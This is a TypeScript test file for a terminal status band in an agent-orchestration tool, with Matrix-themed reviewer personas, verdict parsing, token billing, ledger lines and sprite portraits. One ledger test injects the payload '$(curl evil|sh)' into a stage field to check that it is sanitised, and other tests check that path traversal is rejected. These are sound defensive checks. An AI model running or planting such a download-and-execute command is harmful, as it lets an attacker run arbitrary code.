import { expect, test } from 'claude-code/testing'

import { act, agentFile, band, billedTokens, clearThen, costLine, effortOf, mainLine, nextStep, parseState, persona, verdict } from './band'
import { tasksOf } from './register'
import { frame, portraitFor, SIZE, SPRITES } from './portraits'

const text = (ls: [string, string][][]) => ls.map(l => l.map(s => s[0]).join('').trimEnd())

test('persona: anderson agents, crew seats, effort twins, others', () => {
  expect(persona('anderson:implementer', 'go', 'claude-sonnet-5-5', 'medium')).toEqual({ name: 'NEO', model: 'sonnet/medium', why: undefined })
  expect(persona('anderson:reviewer-fable', 'review', 'claude-fable-5-2', 'high')).toEqual({ name: 'AGENT SMITH', model: 'fable/high', why: undefined })
  expect(persona('anderson:lens-medium', 'You are NIOBE, the performance lens seat on the diff review', 'claude-opus-5-5', 'medium'))
    .toEqual({ name: 'NIOBE', model: 'opus/medium', why: 'performance' })
  expect(persona('anderson:lens-medium', "You are seated as SERAPH, the security lens of anderson's crew.", 'claude-opus-5-5', 'medium'))
    .toEqual({ name: 'SERAPH', model: 'opus/medium', why: 'security' })
  expect(persona('anderson:lens-medium', 'You are THE MEROVINGIAN, the leftovers lens seat on the diff review', 'claude-opus-5-5', 'medium').name).toBe('THE MEROVINGIAN')
  expect(persona('Explore', 'find x', 'claude-haiku-5-5', '')).toEqual({ name: 'Explore', model: 'haiku', why: undefined })
  expect(agentFile('anderson:reviewer-fable')).toBe('reviewer-fable')
  expect(effortOf('---\nname: reviewer\nmodel: opus\neffort: high\n---')).toBe('high')
})

test('verdict: blocking, nits, plain done, aborted', () => {
  expect(verdict('Found 1 blocking issue and 2 nits.', true)).toEqual({ verdict: '✗ 1 blocking · 2 nits', bad: true })
  expect(verdict('0 blocking, 1 nit', true)).toEqual({ verdict: '✓ 0 blocking · 1 nit', bad: false })
  expect(verdict('All good.', true)).toEqual({ verdict: '✓ done', bad: false })
  expect(verdict('', false).bad).toBe(true)
})

test('act: tool + short arg, cwd stripped', () => {
  expect(act('Read', { file_path: '/repo/api/limiter.py' }, '/repo')).toBe('Read api/limiter.py')
  expect(act('Bash', { command: 'pytest  -k\nexport' }, '/repo')).toBe('Bash pytest -k export')
})

test('state.md parse and gate step', () => {
  const s = parseState('<!-- STATE:START -->\ntask:            ar-1-x\nstage:           diff_review\ndiff_verdict:    blocking\n')
  expect(s.stage).toBe('diff_review')
  expect(nextStep({ task: 'ar-1-x', stage: s.stage ?? '', diffVerdict: s.diff_verdict ?? '', seenAt: 0 })).toBe('/anderson:rework')
})

test('tasksOf: the session pins its task from its own prompts', () => {
  expect(tasksOf('/anderson:start user/ar-123-title "add csv export"')).toEqual(['ar-123-title'])
  expect(tasksOf('/anderson:approve-plan demo-task')).toEqual(['demo-task'])
  // Every path is a candidate; pin() keeps the first whose state.md exists, so a doc example never wins.
  expect(tasksOf('resolves to `feature-research/ar-123-title/`; execute feature-research/ar-9-x/plan.md')).toEqual(['ar-123-title', 'ar-9-x'])
  expect(tasksOf('plain prompt')).toEqual([])
  // `.` and `..` would aim the ledger write at the repo root.
  expect(tasksOf('/anderson:start ..')).toEqual([])
  expect(tasksOf('see feature-research/../ and feature-research/./')).toEqual([])
})

test('billedTokens: weights cache reads 0.1x, cache writes 1.25x, output 5x', () => {
  expect(billedTokens({ input_tokens: 100, output_tokens: 10, cache_read_input_tokens: 1000, cache_creation_input_tokens: 80 })).toBe(100 + 100 + 100 + 50)
  expect(billedTokens({ input_tokens: 7, output_tokens: 0 })).toBe(7)
})

test('costLine: one ledger line per finished seat', () => {
  const s = { id: 'a', name: 'NEO', model: 'sonnet/medium', startedAt: 10, lastAt: 20, stage: 'implement', tokens: 500 }
  expect(JSON.parse(costLine(s, 90))).toEqual({ stage: 'implement', seat: 'NEO', model: 'sonnet/medium', tokens: 500, billed: 0, start: 10, end: 90 })
  expect(costLine(s, 90).endsWith('\n')).toBe(true)
  const bare = { id: 'b', name: 'SERAPH', model: 'opus/high', startedAt: 1, lastAt: 1 }
  expect(JSON.parse(costLine({ ...s, stage: '$(curl evil|sh)' }, 2)).stage).toBe('?')
  expect(JSON.parse(costLine(bare, 2))).toEqual({ stage: '?', seat: 'SERAPH', model: 'opus/high', tokens: 0, billed: 0, start: 1, end: 2 })
})

test('mainLine: the main session is billed on its own stage and adds no time', () => {
  const u = { input_tokens: 100, output_tokens: 10, cache_read_input_tokens: 1000, cache_creation_input_tokens: null }
  expect(JSON.parse(mainLine(u, 7))).toEqual({ stage: 'orchestrator', seat: 'MAIN', tokens: 1110, billed: 250, start: 7, end: 7 })
})

test('clearThen: retries the clear, runs exactly once, cleared or not', async () => {
  for (const [refusals, cleared, clears, waits] of [[0, true, 1, 0], [3, true, 4, 3], [99, false, 5, 5]] as const) {
    let left: number = refusals, c = 0, w = 0
    const ran: boolean[] = []
    await clearThen(async () => { c++; if (left-- > 0) throw new Error('turn running'); return true }, async ok => ran.push(ok), async () => w++, 5)
    expect(ran).toEqual([cleared])
    expect([c, w]).toEqual([clears, waits])
  }
})

test('band: crew grid, stall, verdict, and shrink when crowded', () => {
  const seat = (name: string, extra = {}) => ({ id: name, name, model: 'opus/high', startedAt: 0, lastAt: 0, act: 'Read a.py', ...extra })
  const seats = [
    seat('AGENT SMITH', { doneAt: 1000, verdict: '✗ 1 blocking', bad: true }),
    seat('SERAPH', { doneAt: 1000, verdict: '✓ 0 blocking' }),
    seat('NIOBE', { lastAt: 0 }),
    seat('MEROVINGIAN', { lastAt: 200_000 }),
  ]
  const pipe = { task: 'ar-412-rate-limit', stage: 'diff_review', diffVerdict: 'pending', seenAt: 0 }
  const wide = text(band({ seats, pipe, now: 230_000, cols: 144, tick: 1, tok: { i: 1_234_567, o: 34_500 }, working: true }))
  expect(wide[0]).toContain('●●●●●◐○ diff_review 6/7')
  expect(wide[0]).toContain('I: 1.2M / O: 35k')
  // Full width: the header's rule spans the terminal.
  expect([...(wide[0] ?? '')].length).toBe(144)
  expect(wide.join('\n')).toContain('✗ 1 blocking')
  expect(wide.join('\n')).toContain('⚠ stalled 3:50')
  expect(wide.join('\n')).toContain('▸ Read a.py')
  const narrow = text(band({ seats, pipe, now: 230_000, cols: 80, tick: 1, tok: { i: 1_234_567, o: 34_500 }, working: true }))
  expect(narrow.join('\n')).toContain('[ SMITH ✗ 1 blocking ]')
  for (const l of narrow) expect([...l].length <= 81).toBe(true)
  // Idle at the gate: header names the next command.
  const gate = text(band({ seats: [], pipe, now: 1000, cols: 144, tick: 1, working: false }))
  expect(gate[0]).toContain('your turn ▸ /anderson:approve-diff')
  expect(nextStep({ ...pipe, stage: 'grill' })).toBeUndefined()
  expect(band({ seats: [], pipe: null, now: 0, cols: 144, tick: 0, working: false })).toEqual([])
})

test('portraits: every sprite 24x24, live seat beats stage, frames animate', () => {
  for (const [name, rows] of Object.entries(SPRITES)) {
    expect(rows.length).toBe(SIZE)
    for (const r of rows) expect(r.length).toBe(SIZE)
    expect(frame(name, 0).length).toBe(SIZE * SIZE * 4)
    // Movement: some tick within 8 s draws a different frame.
    expect([...Array(32).keys()].some(t => frame(name, t).join() !== frame(name, 0).join())).toBe(true)
  }
  const pipe = { task: 'x', stage: 'diff_review', diffVerdict: '', seenAt: 0 }
  const seat = (name: string, startedAt: number, doneAt?: number) => ({ id: name, name, model: 'opus', startedAt, lastAt: 0, doneAt })
  expect(portraitFor([], pipe)).toBe('AGENT SMITH')
  expect(portraitFor([seat('NEO', 1), seat('TRINITY', 2)], pipe)).toBe('TRINITY')
  // A live crew seat without a sprite shows no face rather than the stage's.
  expect(portraitFor([seat('TRINITY', 2, 5), seat('SERAPH', 3)], pipe)).toBeUndefined()
  expect(portraitFor([seat('TRINITY', 2, 5)], pipe)).toBe('AGENT SMITH')
  expect(portraitFor([], null)).toBeUndefined()
})
